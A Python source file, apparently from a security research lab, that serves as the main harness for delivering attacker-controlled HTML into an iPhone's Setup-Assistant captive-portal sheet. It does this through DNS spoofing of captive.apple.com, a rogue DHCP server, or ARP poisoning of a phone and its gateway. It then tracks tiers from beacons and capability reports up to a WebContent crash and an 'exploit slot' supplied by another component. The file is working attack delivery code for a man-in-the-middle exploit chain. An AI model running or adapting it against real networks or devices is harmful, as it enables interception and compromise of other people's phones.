"""Captive-portal WebKit harness — main entry (Track 3, Agent C).

Raises the Setup-Assistant captive-portal sheet on demand, serves
attacker-controlled HTML into it and watches the tiered acceptance criteria
(AT1..AT7) until the first one fails.

    # decide the mode from the adapter, then run
    python lab/tools/portal/portal.py --mode auto --phone 192.168.8.108

    # force a mode
    python lab/tools/portal/portal.py --mode B --phone 192.168.8.108 \\
        --gateway 192.168.8.1 --resolver 192.168.8.1 --iface Ethernet

    # local mechanics check only (no phone, no AP)
    python lab/tools/portal/portal.py --verify
    python lab/tools/portal/portal.py --selftest

Tiers (stop at the first failure):
    AT1  captive.apple.com resolves to us from a second client
    AT2  an HTTP probe from the phone's IP hits the log
    AT3  operator sees the sheet            (manual)
    AT4  a beacon from the sheet's WebContent arrives
    AT5  a capability report arrives
    AT6  a designated crash page crashes WebContent (syslog)
    AT7  C1's exploit slot runs and its oracle fires
"""
from __future__ import annotations

import argparse
import pathlib
import socket
import struct
import sys
import threading
import time
import urllib.request

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))          # portal/
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))      # lab/tools
import _common as C  # noqa: E402

import dns_spoof  # noqa: E402
import http_server  # noqa: E402

DETECT_PATHS = {"/hotspot-detect.html", "/library/test/success.html"}
SYSLOG_PROCS = ["springboard", "captivenetworksupport", "captiveportal",
                "webkit", "backboardd", "reportcrash"]
SYSLOG_CRASH = ["webcontent", "sigsegv", "exc_bad_access", "reportcrash", "jetsam"]


# ------------------------------------------------------------ adapter probe
def probe_wifi() -> tuple[bool, str | None]:
    """Return (hosted-network supported, best wireless iface)."""
    import subprocess

    iface = None
    try:
        r = subprocess.run(["netsh", "wlan", "show", "drivers"],
                           capture_output=True, text=True, timeout=20)
        out = (r.stdout or "") + (r.stderr or "")
        supported = "Hosted network supported: Yes" in out
    except Exception:  # noqa: BLE001
        supported = False
    try:
        r = subprocess.run(
            ["powershell", "-NoProfile", "-Command",
             "(Get-NetAdapter -Physical | Where-Object "
             "{ $_.NdisPhysicalMedium -eq 802.11 } | "
             "Select-Object -First 1 -ExpandProperty Name)"],
            capture_output=True, text=True, timeout=20)
        iface = (r.stdout or "").strip() or None
    except Exception:  # noqa: BLE001
        iface = None
    return supported, iface


def decide_mode(requested: str) -> str:
    if requested in ("A", "B"):
        return requested
    supported, iface = probe_wifi()
    if supported and iface:
        print(f"[*] adapter probe: hosted network supported on '{iface}' -> Mode A")
        return "A"
    print("[*] adapter probe: no hosted-network adapter "
          f"(supported={supported}, wireless_iface={iface}) -> Mode B")
    return "B"


# --------------------------------------------------------------- AT1 verify
def dns_query(server: str, name: str, qtype: int = 1, port: int = 53,
              timeout: float = 3.0) -> str | None:
    txid = 0x1234
    flags = 0x0100  # RD
    header = struct.pack("!HHHHHH", txid, flags, 1, 0, 0, 0)
    q = b"".join(bytes([len(l)]) + l.encode() for l in name.split(".")) + b"\x00"
    q += struct.pack("!HH", qtype, 1)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    try:
        s.sendto(header + q, (server, port))
        data, _ = s.recvfrom(512)
    except (socket.timeout, OSError):
        return None
    finally:
        s.close()
    if len(data) < 12:
        return None
    _tx, _fl, _qd, an, _ns, _ar = struct.unpack("!HHHHHH", data[:12])
    if an < 1:
        return None
    # walk past the question to the first answer's rdata (A = last 4 bytes)
    # answers use a 0xC00C pointer, so rdata sits at the end for type A
    if qtype == 1 and len(data) >= 4:
        return socket.inet_ntoa(data[-4:])
    return None


def verify_at1(our_ip: str, http_port: int, dns_port: int) -> bool:
    """Local mechanics check: our DNS answers captive.apple.com with us, and
    the detect path reads as captive. A true second-client AT1 still needs a
    laptop on the same network (printed below)."""
    ok = True
    resolved = dns_query("127.0.0.1", "captive.apple.com", 1, dns_port)
    print(f"[AT1-local] captive.apple.com -> {resolved} (expect {our_ip})")
    ok &= resolved == our_ip

    url = f"http://127.0.0.1:{http_port}/hotspot-detect.html"
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            body = r.read()
            captive = r.status == 200 and b"Success" not in body
    except Exception as exc:  # noqa: BLE001
        print(f"[AT1-local] detect fetch failed: {exc}")
        captive = False
    print(f"[AT1-local] detect reads captive={captive}")
    ok &= bool(captive)
    print("[AT1] run from a laptop on the same network:")
    print(f"      nslookup captive.apple.com   # expect {our_ip}")
    print(f"      curl -s http://captive.apple.com:{http_port}/hotspot-detect.html")
    return ok


# ------------------------------------------------------- syslog watcher (AT6)
class SyslogWatcher(threading.Thread):
    def __init__(self, out_path: pathlib.Path, on_crash):
        super().__init__(daemon=True)
        self.out_path = out_path
        self.on_crash = on_crash
        self.lines = 0
        self._stop = threading.Event()

    def run(self) -> None:
        try:
            import asyncio
            from pymobiledevice3.lockdown import create_using_usbmux
            from pymobiledevice3.services.os_trace import OsTraceService
        except Exception as exc:  # noqa: BLE001
            print(f"[!] syslog unavailable ({type(exc).__name__}); AT6 will be unchecked")
            return

        async def pump() -> None:
            ld = await create_using_usbmux()
            svc = OsTraceService(ld)
            await svc.connect()
            handle = self.out_path.open("w", encoding="utf-8")
            try:
                async for entry in svc.syslog():
                    if self._stop.is_set():
                        break
                    image = (getattr(entry, "image_name", "") or "").lower()
                    msg = (getattr(entry, "message", "") or "")
                    lmsg = msg.lower()
                    if not any(p in image for p in SYSLOG_PROCS):
                        continue
                    handle.write(
                        f"{C.now_iso()} {getattr(entry, 'image_name', '?')}"
                        f"[{getattr(entry, 'pid', '?')}] {msg}\n"
                    )
                    handle.flush()
                    self.lines += 1
                    if any(k in lmsg for k in SYSLOG_CRASH):
                        print(f"[AT6-syslog] {getattr(entry, 'image_name', '?')}: {msg[:160]}",
                              flush=True)
                        self.on_crash(msg)
            finally:
                try:
                    handle.close()
                except Exception:  # noqa: BLE001
                    pass
                try:
                    await svc.close()
                    await ld.close()
                except Exception:  # noqa: BLE001
                    pass

        try:
            asyncio.run(pump())
        except Exception as exc:  # noqa: BLE001
            print(f"[!] syslog watcher stopped: {type(exc).__name__}: {exc}")

    def stop(self) -> None:
        self._stop.set()


# ------------------------------------------------------------ tier monitor
class TierMonitor(threading.Thread):
    """Tails the request JSONL and marks AT2/AT4/AT5/AT7 as the phone hits us."""

    def __init__(self, jsonl_path: pathlib.Path, phone_ip: str | None,
                 our_ip: str | None = None):
        super().__init__(daemon=True)
        self.jsonl_path = jsonl_path
        self.phone_ip = phone_ip
        self.our_ip = our_ip
        self.tiers = {"AT2": False, "AT4": False, "AT5": False,
                      "AT6": False, "AT7": False}
        self._stop = threading.Event()
        self._lock = threading.Lock()

    def mark(self, tier: str, why: str) -> None:
        with self._lock:
            first = not self.tiers[tier]
            self.tiers[tier] = True
        if first:
            print(f"[{tier}] {why}", flush=True)

    def _is_phone(self, src: str) -> bool:
        # localhost fetches and our own LAN IP (self-tests over
        # 192.168.8.166) must never be credited as the phone
        if src.startswith("127."):
            return False
        if self.our_ip and src == self.our_ip:
            return False
        # if no phone IP given, any remaining external client counts
        if not self.phone_ip:
            return True
        return src == self.phone_ip

    def run(self) -> None:
        pos = 0
        # wait for the file to appear
        while not self.jsonl_path.exists() and not self._stop.is_set():
            time.sleep(0.2)
        with self.jsonl_path.open("r", encoding="utf-8", errors="replace") as fh:
            while not self._stop.is_set():
                fh.seek(pos)
                chunk = fh.read()
                pos = fh.tell()
                for line in chunk.splitlines():
                    line = line.strip()
                    if not line:
                        continue
                    try:
                        import json
                        rec = json.loads(line)
                    except Exception:  # noqa: BLE001
                        continue
                    src = rec.get("src", "")
                    path = rec.get("path", "")
                    if not self._is_phone(src):
                        continue
                    if path in DETECT_PATHS:
                        self.mark("AT2", f"probe from {src} -> {path}")
                    elif path == "/beacon":
                        self.mark("AT4", f"beacon from {src} ({rec.get('stage') or '-'})")
                    elif path == "/cap":
                        self.mark("AT5", f"capability report from {src}")
                    elif path == "/exploit":
                        self.mark("AT7", f"exploit slot requested by {src}")
                time.sleep(0.5)

    def stop(self) -> None:
        self._stop.set()


# ------------------------------------------------------------------ run
def run(args) -> int:
    C.ensure_dirs()
    mode = decide_mode(args.mode)
    our_ip = args.our_ip or ("192.168.137.1" if mode == "A" else C.local_ipv4())

    jsonl_path = C.log_file("portal", "jsonl")
    text_path = C.log_file("portal")
    syslog_path = C.LOGS / f"portal-{C.stamp()}-syslog.txt"

    print(f"[*] mode={mode} our_ip={our_ip} phone={args.phone or '?'}")
    print(f"[*] jsonl={jsonl_path}")

    if args.verify:
        # start HTTP + DNS locally, verify AT1 mechanics, then exit
        httpd, handles = http_server.make_server(our_ip, mode, "127.0.0.1",
                                                 args.http_port, jsonl_path, text_path)
        dns = dns_spoof.DnsUdpServer(our_ip, "127.0.0.1", args.dns_port)
        threading.Thread(target=httpd.serve_forever, daemon=True).start()
        threading.Thread(target=dns.serve_forever, daemon=True).start()
        time.sleep(0.4)
        ok = verify_at1(our_ip, args.http_port, args.dns_port)
        httpd.shutdown()
        dns.stop()
        for h in handles:
            h.flush()
            h.close()
        return 0 if ok else 1

    # ---- HTTP on the real ports (needs admin for :80 / :53) ------------
    httpd, handles = http_server.make_server(our_ip, mode, "0.0.0.0",
                                             args.http_port, jsonl_path, text_path)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    print(f"[*] HTTP on :{args.http_port}")

    # ---- DNS ------------------------------------------------------------
    dns = None
    arp = None
    dhcp = None
    if mode == "A":
        dns = dns_spoof.DnsUdpServer(our_ip, "0.0.0.0", args.dns_port)
        threading.Thread(target=dns.serve_forever, daemon=True).start()
        print(f"[*] DNS on :{args.dns_port} (mode A, all names -> {our_ip})")
        # Mode A also needs DHCP + option 114
        try:
            import dhcp_server
            dhcp = dhcp_server.DhcpServer(our_ip, args.subnet,
                                          f"http://{our_ip}/portal")
            threading.Thread(target=dhcp.serve_forever, daemon=True).start()
            print(f"[*] DHCP on :67 subnet={args.subnet} (option 114 set)")
        except Exception as exc:  # noqa: BLE001
            print(f"[!] DHCP not started: {type(exc).__name__}: {exc}")
        # best-effort AP enable
        supported, wifi_iface = probe_wifi()
        if supported:
            print("[*] hosted network supported; start it with:")
            print("      netsh wlan set hostednetwork mode=allow ssid=Portal key=passw0rd")
            print("      netsh wlan start hostednetwork")
        else:
            print("[!] no hosted-network adapter: Mode A cannot host an AP here")
    else:
        # Mode B: sniff DNS in-path + ARP poison
        if args.iface and args.phone:
            dns = dns_spoof.DnsInlineSniffer(args.iface, args.phone,
                                             args.resolver, our_ip)
            threading.Thread(target=dns.serve_forever, daemon=True).start()
            print(f"[*] DNS sniff on {args.iface} (mode B)")
            try:
                import arp_spoof
                arp = arp_spoof.ArpSpoofer(phone=args.phone, gateway=args.gateway,
                                           resolver=args.resolver, iface=args.iface)
                threading.Thread(target=arp.run, kwargs={"duration": args.duration},
                                 daemon=True).start()
                print("[*] ARP poisoner running (phone<->gateway, +resolver)")
            except Exception as exc:  # noqa: BLE001
                print(f"[!] ARP not started: {type(exc).__name__}: {exc}")
        else:
            print("[!] mode B needs --iface and --phone; DNS/ARP not started")

    # ---- syslog watcher (AT6) ------------------------------------------
    watcher = None
    if not args.no_syslog:
        def on_crash(msg: str) -> None:
            if monitor is not None:
                monitor.mark("AT6", f"crash signal: {msg[:80]}")

        monitor = TierMonitor(jsonl_path, args.phone, our_ip)
        watcher = SyslogWatcher(syslog_path, on_crash)
        watcher.start()
        print(f"[*] syslog watcher -> {syslog_path}")
    else:
        monitor = TierMonitor(jsonl_path, args.phone, our_ip)

    # ---- tier monitor ---------------------------------------------------
    monitor.start()
    print("[*] watching tiers; bring the phone to Hello and join/spoof")
    print("[*] AT3 = operator confirms the sheet is visible (not automated)")

    started = time.time()
    try:
        while True:
            if args.duration and time.time() - started >= args.duration:
                break
            time.sleep(0.5)
    except KeyboardInterrupt:
        print("\n[*] interrupted")

    # ---- teardown + summary --------------------------------------------
    print("\n[*] stopping components")
    monitor.stop()
    if watcher:
        watcher.stop()
    try:
        httpd.shutdown()
        httpd.server_close()
    except Exception:  # noqa: BLE001
        pass
    if dns:
        dns.stop()
    if arp:
        # stop the poison loop FIRST: restore() alone is racy — the loop
        # re-poisons every 2 s and would fire once more after the restore,
        # leaving poisoned mappings behind when the process exits
        arp.stop()
        arp.restore()
    if dhcp:
        dhcp.stop()
    for h in handles:
        h.flush()
        h.close()

    return summarize(monitor, args)


def summarize(monitor: TierMonitor, args) -> int:
    order = ["AT2", "AT3", "AT4", "AT5", "AT6", "AT7"]
    print("\n=== tier summary ===")
    # AT3 is manual; report what we saw
    for t in order:
        if t == "AT3":
            print("  AT3  operator-confirm  (not instrumented)")
            continue
        state = "PASS" if monitor.tiers.get(t) else "FAIL"
        print(f"  {t}  {state}")
    first_fail = next((t for t in order
                       if t != "AT3" and not monitor.tiers.get(t)), None)
    if first_fail:
        print(f"\n[!] first failure: {first_fail}")
        if first_fail == "AT2":
            print("    -> §11 row1: DNS not answered, or phone cached a validated state")
        elif first_fail == "AT4":
            print("    -> §11 row5: sheet but no beacon (JS blocked / CSP)")
        elif first_fail == "AT6":
            print("    -> crash page absent (C1) or bug not JIT-less-reachable")
        elif first_fail == "AT7":
            print("    -> C1 has not dropped pages/exploit.html")
    else:
        print("\n[+] all instrumented tiers passed")
    # honest gate note
    print("\n[gate] AT6/AT7 need a C1 JIT-less WebKit candidate; "
          "the 27.3 set is extracted but not yet JIT-classified.")
    return 0 if first_fail in (None, "AT3") else 1


def main() -> int:
    C.setup_console()
    ap = argparse.ArgumentParser(description="Captive-portal WebKit harness")
    ap.add_argument("--mode", default="auto", choices=["auto", "A", "B"])
    ap.add_argument("--our-ip", default=None)
    ap.add_argument("--phone", default=None, help="phone IP (Mode B / tier filter)")
    ap.add_argument("--gateway", default="192.168.8.1")
    ap.add_argument("--resolver", default="192.168.8.1")
    ap.add_argument("--iface", default=None, help="Mode B capture interface")
    ap.add_argument("--subnet", default="192.168.137.0/24", help="Mode A DHCP subnet")
    ap.add_argument("--http-port", type=int, default=80)
    ap.add_argument("--dns-port", type=int, default=53)
    ap.add_argument("--duration", type=float, default=0.0, help="0 = until Ctrl+C")
    ap.add_argument("--no-syslog", action="store_true")
    ap.add_argument("--verify", action="store_true",
                    help="local AT1 mechanics check, then exit")
    ap.add_argument("--selftest", action="store_true",
                    help="run the HTTP selftest, then exit")
    args = ap.parse_args()

    if args.selftest:
        return http_server.selftest(args.http_port if args.http_port != 80 else 8080)
    return run(args)


if __name__ == "__main__":
    raise SystemExit(main())
